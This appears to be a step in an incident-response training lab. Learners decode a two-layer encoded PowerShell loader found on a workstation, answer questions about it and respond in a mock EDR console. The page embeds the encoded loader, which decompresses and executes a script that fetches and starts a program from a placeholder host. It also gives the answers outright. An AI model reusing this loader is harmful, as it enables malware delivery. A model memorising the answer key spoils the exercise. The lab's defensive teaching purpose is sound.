## 5. Decode the suspicious command

AL-5207 is an encoded PowerShell command on purchase-pc03, started from a shortcut on a mounted disk image. At Lotus Lake the encoded command turned out to be an IT backup. Don't assume either way: decode it.

[Open the command in CyberChef]({{site}}cyberchef/#recipe=From_Base64%28%27A-Za-z0-9%252B/%253D%27,true,false%29Decode_text%28%27UTF-16LE%2520%281200%29%27%29&input=SkFCaUFEMEFKd0JJQURRQWN3QkpBRUVBUVFCQkFFRUFRUUJCQUVFQVF3QXZBREVBVndCUEFIY0FWd0J4QUVVQVRRQkNBRklBUmdBNUFETUFOd0JHQUZFQWR3Qk1BRThBVVFCTEFGQUFUUUJ5QUdjQWVnQk5BRkVBYVFCeUFGTUFVUUIxQUhNQVNRQkpBRGNBYUFCNEFHc0FNQUJzQUdVQWJnQmFBRk1BV1FBeUFFOEFVZ0JzQUhJQVRnQkRBRkFBY2dBckFESUFkUUJ0QURjQWRRQTFBRFVBZUFBMEFIVUFhUUEyQUdZQWN3QlNBR29BVXdCSUFGa0FNUUJHQUVrQVdnQllBRkFBYkFCNEFHRUFUQUIwQUVjQVNBQnBBRFFBUXdCWkFEZ0FOUUJtQUc4QWJBQndBRTRBYkFCb0FEZ0FTQUJ2QUhFQU5nQTFBRFFBWmdCSUFFd0FjQUF2QUhRQWJRQkRBRllBVFFCdUFGWUFTd0JIQURrQWJnQTBBSE1BTWdBM0FGa0FjUUIxQURNQVNnQTBBREFBT1FCTEFEY0FOQUJPQURVQWNBQTJBRVlBUWdCTkFFa0FWUUF3QUdFQVdBQlFBR2NBVEFBMEFGRUFVZ0F2QURJQVlRQXdBSG9BVVFCeEFGVUFPUUJUQUc0QVNnQXJBRUlBVmdBMEFEY0FUQUI0QUVjQVdRQm5BRzBBT0FBMEFGSUFLd0JLQUU0QVRnQkRBR0lBV2dBdkFGVUFOd0JQQURFQU5BQXJBRTRBWndCUkFGa0FjQUEzQUM4QVNBQTJBRm9BUkFCU0FHRUFNZ0IxQUdVQVZnQlhBRFlBZUFCNEFGRUFkQUJZQUdFQU5BQkpBRGNBUmdCb0FEVUFVd0J3QUdjQVlRQlpBRFFBY1FBckFEQUFaZ0J3QUhZQWRnQnJBRkVBY3dCSkFGUUFZZ0EzQURJQVZBQkhBRUVBVEFBNEFHSUFOQUJIQUZnQVpnQnZBSG9BVkFBMUFHNEFiZ0JXQUdjQVV3QkVBR29BVUFCT0FIZ0FiQUJDQUhJQWVnQllBRllBY2dCdUFHd0FVUUJ4QUhRQVFnQmxBRTRBV2dCTEFHOEFWUUF4QUNzQVFRQkxBRzhBVUFCeEFDc0Fjd0JOQUVFQVVRQkJBRUVBSndBN0FDUUFiUUE5QUU0QVpRQjNBQzBBVHdCaUFHb0FaUUJqQUhRQUlBQkpBRThBTGdCTkFHVUFiUUJ2QUhJQWVRQlRBSFFBY2dCbEFHRUFiUUFvQUN3QVd3QkRBRzhBYmdCMkFHVUFjZ0IwQUYwQU9nQTZBRVlBY2dCdkFHMEFRZ0JoQUhNQVpRQTJBRFFBVXdCMEFISUFhUUJ1QUdjQUtBQWtBR0lBS1FBcEFEc0FTUUJGQUZnQUlBQW9BRTRBWlFCM0FDMEFUd0JpQUdvQVpRQmpBSFFBSUFCSkFFOEFMZ0JUQUhRQWNnQmxBR0VBYlFCU0FHVUFZUUJrQUdVQWNnQW9BRTRBWlFCM0FDMEFUd0JpQUdvQVpRQmpBSFFBSUFCSkFFOEFMZ0JEQUc4QWJRQndBSElBWlFCekFITUFhUUJ2QUc0QUxnQkhBSG9BYVFCd0FGTUFkQUJ5QUdVQVlRQnRBQ2dBSkFCdEFDd0FXd0JKQUU4QUxnQkRBRzhBYlFCd0FISUFaUUJ6QUhNQWFRQnZBRzRBTGdCREFHOEFiUUJ3QUhJQVpRQnpBSE1BYVFCdkFHNEFUUUJ2QUdRQVpRQmRBRG9BT2dCRUFHVUFZd0J2QUcwQWNBQnlBR1VBY3dCekFDa0FLUUFwQUM0QVVnQmxBR0VBWkFCVUFHOEFSUUJ1QUdRQUtBQXBBQT09) (From Base64, then Decode text as UTF-16LE), or run the Linux cell. That is only the first layer. What comes out is another small script holding a second blob: read what the script does with that blob, and add the operations in CyberChef that undo it.

- [ ] Decode both layers
- [ ] What does the inner script fetch, from where, where does it save it, and how does it start it?
- [ ] Match each line of the script to a row in edr-processes.csv and a line in proxy.log
- [ ] Why did h.singh think he was opening a PDF? (suspect/lnk-parsed.txt and the disk image's file list)

Now open the EDR console. It shows detections on two hosts. Give every detection a verdict. One host is under attack: respond on it the way the evidence says (isolate the host, stop the program that is still running, and quarantine its file so the scheduled task can't start it again). The other host is doing approved work: respond on nothing there.

```tool edr
{"isolate": ["purchase-pc03"], "kill": ["purchase-pc03|5610"], "quarantine": ["purchase-pc03|C:\\Users\\h.singh\\AppData\\Roaming\\Microsoft\\Teams\\tmupd.exe"], "verdicts": {"purchase-pc03|5516": "tp", "purchase-pc03|5524": "tp", "purchase-pc03|5610": "tp", "purchase-pc03|5644": "tp", "erp01|3376": "fp"}, "n": 8, "blank": ["isolate", "kill", "quarantine", "verdicts"]}
```

- [ ] A verdict on all five detections
- [ ] Isolate, kill and quarantine on purchase-pc03 only, and save the response

?> From which host name does the inner script download its file? :: cdn.drawings-share.example

?> Under which file name does it save the download? :: tmupd.exe

?> What PID does the downloaded program have in the EDR? :: 5610

?> What is the name of the scheduled task it creates? :: TeamsUpdateCheck
